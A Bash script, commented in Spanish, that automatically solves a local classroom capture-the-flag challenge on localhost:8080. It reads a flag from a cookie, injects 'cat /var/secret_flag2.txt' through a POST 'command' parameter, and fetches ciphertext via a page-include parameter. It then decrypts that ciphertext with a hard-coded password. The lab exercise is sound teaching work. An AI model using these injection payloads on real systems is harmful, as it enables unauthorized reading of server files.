#!/bin/bash

# ==============================================================================
# Script de resolución automática del CTF SSI
# ==============================================================================

# URL base del reto desplegado en local
URL="http://localhost:8080"

echo "[*] Iniciando resolución automática del CTF en $URL..."
echo "------------------------------------------------------------"

# ------------------------------------------------------------------------------
# 🚩 FLAG 1: Fase de Reconocimiento (Cookies HTTP)
# ------------------------------------------------------------------------------
echo -n "[+] Obteniendo Flag 1 (Reconocimiento Cookies): "
# Usamos -I en curl para leer las cabeceras HTTP (donde viaja el Set-Cookie)
FLAG1=$(curl -s -I $URL | grep -oE 'CTF\{1_[a-zA-Z0-9_]+\}')

if [ -n "$FLAG1" ]; then
    echo -e "\e[32m$FLAG1\e[0m"
else
    echo -e "\e[31mNo encontrada\e[0m"
fi

# ------------------------------------------------------------------------------
# 🚩 FLAG 2: Fase de Explotación (Command Injection)
# ------------------------------------------------------------------------------
echo -n "[+] Obteniendo Flag 2 (Command Injection): "
# Inyectamos el comando para leer el archivo secreto mandando un POST con el parámetro 'command'
FLAG2=$(curl -s -X POST -d "command=cat /var/secret_flag2.txt" $URL | grep -oE 'CTF\{2_[a-zA-Z0-9_]+\}')

if [ -n "$FLAG2" ]; then
    echo -e "\e[32m$FLAG2\e[0m"
else
    echo -e "\e[31mNo encontrada\e[0m"
fi

# ------------------------------------------------------------------------------
# 🚩 FLAG 3: Fase de Criptografía (OpenSSL AES-256-CBC)
# ------------------------------------------------------------------------------
echo -n "[+] Obteniendo Flag 3 (Descifrado AES): "
# Obtenemos el texto cifrado de la web
CIPHER=$(curl -s "$URL/index.php?page=templates/flag.html" | grep -oE 'U2FsdGVkX1[a-zA-Z0-9/+]+={0,2}' | head -n 1)

if [ -n "$CIPHER" ]; then
    # Intentamos descifrar y silenciamos la "basura" de OpenSSL con 2>/dev/null
    FLAG3=$(echo "$CIPHER" | openssl enc -aes-256-cbc -d -a -pass pass:ceti -pbkdf2 2>/dev/null)
    
    # Comprobamos si la flag descifrada empieza correctamente por "CTF{"
    if [[ $FLAG3 == CTF{3_* ]]; then
        echo -e "\e[32m$FLAG3\e[0m"
    else
        # AQUÍ ESTÁ TU MENSAJE PERSONALIZADO EN ROJO
        echo -e "\n\e[31m❌ [ACCESO DENEGADO] La clave del profesor es incorrecta.\e[0m"
    fi
else
    echo -e "\e[31mNo se encontró el texto cifrado\e[0m"
fi